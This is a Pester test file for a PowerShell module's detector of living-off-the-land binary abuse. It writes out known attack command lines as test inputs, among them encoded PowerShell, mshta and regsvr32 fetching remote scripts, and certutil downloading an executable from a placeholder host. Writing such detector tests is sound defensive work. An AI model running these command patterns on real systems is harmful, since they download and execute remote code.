<#
    Tests for Get-BkLolbinIndicator. Cards and command lines are made up. The
    last Describe loads the module's own lolbins.json (no system access) to
    prove each shipped pattern on real-shaped command lines.
#>

BeforeAll {
    $script:ManifestPath = Join-Path -Path $PSScriptRoot -ChildPath '..\..\..\..\..\src\BloatKiller\BloatKiller.psd1'
    Import-Module -Name $ManifestPath -Force -ErrorAction Stop
    $shared = Join-Path $PSScriptRoot '..\..\..\..\Shared'
    . (Join-Path $shared 'New-BkFakeScanItem.ps1')
    . (Join-Path $shared 'New-BkFakeCard.ps1')
    . (Join-Path $shared 'New-BkFakeRuleSet.ps1')
    . (Join-Path $shared 'New-BkFakeContext.ps1')

    # A card of the given kind with the given item and running copies (command lines).
    function New-Card {
        param([string] $Kind = 'Process', $Item, [string[]] $RunningCommandLines = @())
        $card = New-BkFakeCard
        $card.Kind = $Kind
        $card.Item = $Item
        $card.Processes = @($RunningCommandLines | ForEach-Object {
                [pscustomobject]@{ Process = New-BkFakeScanItem 'BloatKiller.Process' @{ CommandLine = $_ } }
            })
        $card
    }

    function New-ProcessCard([AllowNull()] [string] $CommandLine) {
        New-Card -Item (New-BkFakeScanItem 'BloatKiller.Process' @{ CommandLine = $CommandLine })
    }

    function Get-Indicator {
        param($Card, $Rules = (New-BkFakeRuleSet))
        $context = New-BkFakeContext -Rules $Rules
        InModuleScope BloatKiller -Parameters @{ Card = $Card; Context = $context } {
            param($Card, $Context)
            @(Get-BkLolbinIndicator -Card $Card -Context $Context)
        }
    }
}

AfterAll {
    Remove-Module -Name BloatKiller -Force -ErrorAction SilentlyContinue
}

Describe 'Get-BkLolbinIndicator' {
    Context 'where the command lines come from' {
        It 'fires on a process command line' {
            $result = Get-Indicator (New-ProcessCard 'powershell.exe -enc AAAA')
            $result.Count | Should -Be 1
            $result[0].Id | Should -BeExactly 'Lolbin.KnownAbuse'
            $result[0].Category | Should -BeExactly 'Malicious'
            $result[0].Severity | Should -BeExactly 'High'
            $result[0].Reason | Should -BeExactly 'A made-up reason.'
            $result[0].Detail | Should -BeExactly 'fake-encoded: powershell.exe -enc AAAA'
        }

        It 'fires on a service executable and arguments' {
            $item = New-BkFakeScanItem 'BloatKiller.Service' @{ ExecutablePath = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; Arguments = '-enc AAAA' }
            (Get-Indicator (New-Card -Kind Service -Item $item)).Id | Should -BeExactly 'Lolbin.KnownAbuse'
        }

        It 'fires on a startup item' {
            $item = New-BkFakeScanItem 'BloatKiller.StartupItem' @{ ExecutablePath = 'powershell.exe'; Arguments = '-enc AAAA' }
            (Get-Indicator (New-Card -Kind StartupItem -Item $item)).Id | Should -BeExactly 'Lolbin.KnownAbuse'
        }

        It 'fires on a task Exec action' {
            $actions = @(
                [pscustomobject]@{ Type = 'ComHandler'; ExecutablePath = $null; Arguments = $null }
                [pscustomobject]@{ Type = 'Exec'; ExecutablePath = 'powershell.exe'; Arguments = '-enc AAAA' }
            )
            $item = New-BkFakeScanItem 'BloatKiller.ScheduledTask' @{ Actions = $actions }
            (Get-Indicator (New-Card -Kind ScheduledTask -Item $item)).Id | Should -BeExactly 'Lolbin.KnownAbuse'
        }

        It 'ignores a task ComHandler action' {
            $actions = @([pscustomobject]@{ Type = 'ComHandler'; ExecutablePath = 'powershell.exe'; Arguments = '-enc AAAA' })
            $item = New-BkFakeScanItem 'BloatKiller.ScheduledTask' @{ Actions = $actions }
            Get-Indicator (New-Card -Kind ScheduledTask -Item $item) | Should -BeNullOrEmpty
        }

        It 'fires on a running copy of a startup card' {
            $item = New-BkFakeScanItem 'BloatKiller.StartupItem' @{ ExecutablePath = 'C:\Fake\app.exe'; Arguments = $null }
            $card = New-Card -Kind StartupItem -Item $item -RunningCommandLines 'powershell.exe -enc AAAA'
            (Get-Indicator $card).Id | Should -BeExactly 'Lolbin.KnownAbuse'
        }

        It 'lists the same command once when the item and its copy both have it' {
            $card = New-Card -Item (New-BkFakeScanItem 'BloatKiller.Process' @{ CommandLine = 'powershell.exe -enc AAAA' }) -RunningCommandLines 'powershell.exe -enc AAAA'
            $result = Get-Indicator $card
            $result.Count | Should -Be 1
            $result[0].Detail | Should -BeExactly 'fake-encoded: powershell.exe -enc AAAA'
        }
    }

    Context 'matching' {
        It 'fires on <CommandLine>' -ForEach @(
            @{ CommandLine = 'powershell -enc AAAA' }
            @{ CommandLine = '"C:\Windows\System32\WindowsPowerShell\v1.0\PowerShell.EXE" -enc A' }
        ) {
            (Get-Indicator (New-ProcessCard $CommandLine)).Id | Should -BeExactly 'Lolbin.KnownAbuse'
        }

        It 'gives nothing for <CommandLine>' -ForEach @(
            @{ CommandLine = 'powershell.exe -File C:\Fake\a.ps1' }
            @{ CommandLine = $null }
            @{ CommandLine = 'notepad.exe -enc AAAA' }
        ) {
            Get-Indicator (New-ProcessCard $CommandLine) | Should -BeNullOrEmpty
        }

        It 'gives one indicator for two matching rules, with both ids and reasons' {
            $rules = New-BkFakeRuleSet -Lolbins @(
                @{ Id = 'first-rule'; Binary = 'powershell.exe'; ArgumentPattern = '-enc'; Reason = 'First reason.' }
                @{ Id = 'second-rule'; Binary = 'powershell.exe'; ArgumentPattern = 'AAAA'; Reason = 'Second reason.' }
            )
            $result = Get-Indicator (New-ProcessCard 'powershell.exe -enc AAAA') $rules
            $result.Count | Should -Be 1
            $result[0].Reason | Should -BeExactly 'First reason. Second reason.'
            $result[0].Detail | Should -BeExactly 'first-rule: powershell.exe -enc AAAA; second-rule: powershell.exe -enc AAAA'
        }
    }
}

Describe 'Get-BkLolbinIndicator with the shipped lolbins.json' {
    BeforeAll {
        $script:ShippedContext = New-BkFakeContext -Rules (InModuleScope BloatKiller { Get-BkRuleSet })

        function Test-Fires([string] $CommandLine) {
            $card = New-ProcessCard $CommandLine
            $result = InModuleScope BloatKiller -Parameters @{ Card = $card; Context = $script:ShippedContext } {
                param($Card, $Context)
                @(Get-BkLolbinIndicator -Card $Card -Context $Context)
            }
            $result.Count -eq 1
        }
    }

    It 'fires on <CommandLine>' -ForEach @(
        @{ CommandLine = 'powershell.exe -NoProfile -enc SQBFAFgA' }
        @{ CommandLine = 'powershell.exe -EncodedCommand SQBFAFgA' }
        @{ CommandLine = 'powershell.exe -e SQBFAFgA' }
        @{ CommandLine = 'powershell.exe -ec SQBFAFgA' }
        @{ CommandLine = 'powershell.exe /enc SQBFAFgA' }
        @{ CommandLine = ('powershell.exe {0}enc SQBFAFgA' -f [char]0x2013) }
        @{ CommandLine = 'mshta https://example.invalid/a.hta' }
        @{ CommandLine = 'rundll32 javascript:"\..\mshtml,RunHTMLApplication"' }
        @{ CommandLine = 'rundll32 C:\Users\Someone\AppData\Local\Temp\a.dll,Run' }
        @{ CommandLine = 'regsvr32 /s /n /u /i:https://example.invalid/a.sct scrobj.dll' }
        @{ CommandLine = 'certutil.exe -urlcache -split -f https://example.invalid/a a.exe' }
        @{ CommandLine = 'wscript C:\Users\Someone\AppData\Local\Temp\a.vbs' }
        @{ CommandLine = 'wscript "C:\Users\John Smith\AppData\Local\Temp\my script.vbs"' }
    ) {
        Test-Fires $CommandLine | Should -BeTrue
    }

    It 'stays quiet on <CommandLine>' -ForEach @(
        @{ CommandLine = 'powershell.exe -ExecutionPolicy Bypass -File x.ps1' }
        @{ CommandLine = 'mshta "C:\Program Files\FakeVendor\help.hta"' }
        @{ CommandLine = 'rundll32 shell32.dll,Control_RunDLL' }
        @{ CommandLine = 'regsvr32 /s "C:\Program Files\FakeVendor\x.dll"' }
        @{ CommandLine = 'certutil -hashfile x SHA256' }
        @{ CommandLine = 'wscript "C:\Program Files\FakeVendor\logon.vbs"' }
        @{ CommandLine = 'cscript C:\Temp\data.json' }
    ) {
        Test-Fires $CommandLine | Should -BeFalse
    }
}
